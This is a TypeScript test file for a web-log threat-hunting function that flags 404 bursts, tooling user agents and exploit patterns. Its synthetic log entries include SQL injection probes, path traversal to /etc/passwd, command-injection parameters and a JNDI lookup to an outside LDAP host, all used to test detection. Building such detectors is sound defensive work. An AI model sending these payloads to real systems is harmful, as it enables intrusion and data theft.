import { test } from 'node:test';
import assert from 'node:assert/strict';
import { mkdtempSync, rmSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import type { DatabaseSync } from 'node:sqlite';
import { huntWeb } from '../hunts.js';
import { openDb, createDataset } from '../store.js';

function withTempDb(fn: (db: DatabaseSync, ds: number) => void): void {
  const dir = mkdtempSync(join(tmpdir(), 'th-web-'));
  const db = openDb(join(dir, 'test.db'));
  try {
    const ds = createDataset(db, 't1', 'events1', 'events').id;
    fn(db, ds);
  } finally {
    db.close();
    rmSync(dir, { recursive: true, force: true, maxRetries: 3 });
  }
}

type EvRow = Partial<Record<'ts' | 'src_ip' | 'dst_ip' | 'dst_port' | 'method' | 'uri' | 'status' | 'user_agent', number | string | null>>;

const insertEvent = (db: DatabaseSync, datasetId: number, row: EvRow): void => {
  db.prepare('INSERT INTO events (dataset_id, ts, src_ip, dst_ip, dst_port, method, uri, status, user_agent) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?)').run(
    datasetId,
    row.ts ?? null, row.src_ip ?? null, row.dst_ip ?? null, row.dst_port ?? null,
    row.method ?? null, row.uri ?? null, row.status ?? null, row.user_agent ?? null,
  );
};

const httpEvent = (db: DatabaseSync, ds: number, src: string, uri: string, status: number, ua: string | null, dst = '10.0.0.2'): void => {
  insertEvent(db, ds, { ts: 1000, src_ip: src, dst_ip: dst, dst_port: 80, method: 'GET', uri, status, user_agent: ua });
};

test('404-burst: a source with enough 404s is flagged with samples and scaling', () => {
  withTempDb((db, ds) => {
    for (let i = 0; i < 22; i++) httpEvent(db, ds, '10.0.0.5', `/wp-${i}.php`, 404, 'Mozilla/5.0 (Windows NT 10.0)');
    for (let i = 0; i < 19; i++) httpEvent(db, ds, '10.0.0.6', `/a-${i}.php`, 404, 'Mozilla/5.0 (Windows NT 10.0)');
    const r = huntWeb(db, ds, { min404: 20 });
    const burst = r.filter((f) => f.kind === '404-burst');
    assert.equal(burst.length, 1);
    assert.equal(burst[0].src_ip, '10.0.0.5');
    assert.equal(burst[0].conns, 22);
    assert.equal(burst[0].score, 55);
    assert.ok(burst[0].samples.length > 0 && burst[0].samples.length <= 3);
    assert.ok(burst[0].detail.includes('404'));
  });
});

test('404-burst score scales with volume', () => {
  withTempDb((db, ds) => {
    for (let i = 0; i < 60; i++) httpEvent(db, ds, '10.0.0.7', `/s-${i}.php`, 404, null);
    const burst = huntWeb(db, ds, { min404: 20 }).find((f) => f.kind === '404-burst');
    assert.ok(burst);
    assert.equal(burst.score, 65);
  });
});

test('suspicious-ua: tooling agents flagged, browsers and normal traffic not', () => {
  withTempDb((db, ds) => {
    httpEvent(db, ds, '10.0.0.5', '/api/x', 200, 'curl/8.0.1');
    httpEvent(db, ds, '10.0.0.5', '/api/y', 200, 'curl/8.0.1');
    httpEvent(db, ds, '10.0.0.5', '/api/z', 200, 'python-requests/2.31');
    httpEvent(db, ds, '10.0.0.6', '/page', 200, 'Mozilla/5.0 (Windows NT 10.0) Chrome/120.0');
    httpEvent(db, ds, '10.0.0.8', '/p', 200, null); // empty UA is its own signal (the dataset has real UAs to contrast)
    const r = huntWeb(db, ds);
    const uas = r.filter((f) => f.kind === 'suspicious-ua');
    assert.equal(uas.length, 3); // (src, ua) groups: .5+curl, .5+python-requests, .8+empty
    const curl = uas.find((f) => (f.detail ?? '').includes('curl'));
    assert.ok(curl);
    assert.equal(curl.src_ip, '10.0.0.5');
    assert.equal(curl.conns, 2);
    assert.equal(curl.score, 50);
    assert.ok(uas.some((f) => f.src_ip === '10.0.0.8'));
    assert.ok(!uas.some((f) => f.src_ip === '10.0.0.6'));
  });
});

test('suspicious-ua: a dataset with no user-agents at all is not flagged (nothing to contrast)', () => {
  withTempDb((db, ds) => {
    for (let i = 0; i < 5; i++) httpEvent(db, ds, '10.0.0.5', `/p${i}`, 200, null);
    httpEvent(db, ds, '10.0.0.6', '/p', 200, '');
    const r = huntWeb(db, ds);
    assert.ok(!r.some((f) => f.kind === 'suspicious-ua'));
  });
});

test('exploit-pattern: bare product words in ordinary paths are not flagged', () => {
  withTempDb((db, ds) => {
    httpEvent(db, ds, '10.0.0.6', '/powershell-cheatsheet.html', 200, 'Mozilla/5.0');
    httpEvent(db, ds, '10.0.0.6', '/docs/uname-and-uname-utilities', 200, 'Mozilla/5.0');
    assert.ok(!huntWeb(db, ds).some((f) => f.kind === 'exploit-pattern'));
  });
});

test('exploit-pattern: sqli probes pinned (encoded union select, quote-or-equals)', () => {
  withTempDb((db, ds) => {
    httpEvent(db, ds, '10.0.0.5', '/search?q=union%20select%20password', 200, 'Mozilla/5.0');
    httpEvent(db, ds, '10.0.0.5', "/login?u=admin' or '1'='1", 200, 'Mozilla/5.0');
    const ex = huntWeb(db, ds).filter((f) => f.kind === 'exploit-pattern');
    // same (src, dst, tag) -> one finding, both probe uris as samples
    assert.equal(ex.length, 1);
    assert.equal(ex[0].conns, 2);
    assert.equal(ex[0].samples.length, 2);
    assert.ok(ex[0].detail.includes('sqli-probe'));
  });
});

test('exploit-pattern: traversal, cmd injection and jndi flagged at 90', () => {
  withTempDb((db, ds) => {
    httpEvent(db, ds, '10.0.0.5', '/index.php?cmd=whoami', 200, 'Mozilla/5.0');
    httpEvent(db, ds, '10.0.0.5', '/..%2f..%2fetc/passwd', 200, 'Mozilla/5.0');
    httpEvent(db, ds, '10.0.0.9', '/api/${jndi:ldap://203.0.113.9}', 200, 'Mozilla/5.0');
    httpEvent(db, ds, '10.0.0.6', '/normal/page?q=1', 200, 'Mozilla/5.0');
    const r = huntWeb(db, ds);
    const ex = r.filter((f) => f.kind === 'exploit-pattern');
    assert.equal(ex.length, 3);
    assert.ok(ex.every((f) => f.score === 90));
    assert.ok(ex.some((f) => f.src_ip === '10.0.0.9' && f.samples[0].includes('jndi')));
    assert.ok(!r.some((f) => f.src_ip === '10.0.0.6'));
  });
});

test('limit caps the ranked list', () => {
  withTempDb((db, ds) => {
    httpEvent(db, ds, '10.0.0.5', '/x?cmd=id', 200, null);
    httpEvent(db, ds, '10.0.0.6', '/y?cmd=id', 200, null);
    httpEvent(db, ds, '10.0.0.7', '/z?exec=uname', 200, null);
    const r = huntWeb(db, ds, { limit: 2 });
    assert.equal(r.length, 2);
    assert.equal(r[0].score, 90);
  });
});

test('datasets without http events come back empty', () => {
  withTempDb((db, ds) => {
    insertEvent(db, ds, { ts: 1000, src_ip: '10.0.0.5', dst_ip: '10.0.0.2', dst_port: 445 });
    assert.deepEqual(huntWeb(db, ds), []);
  });
});
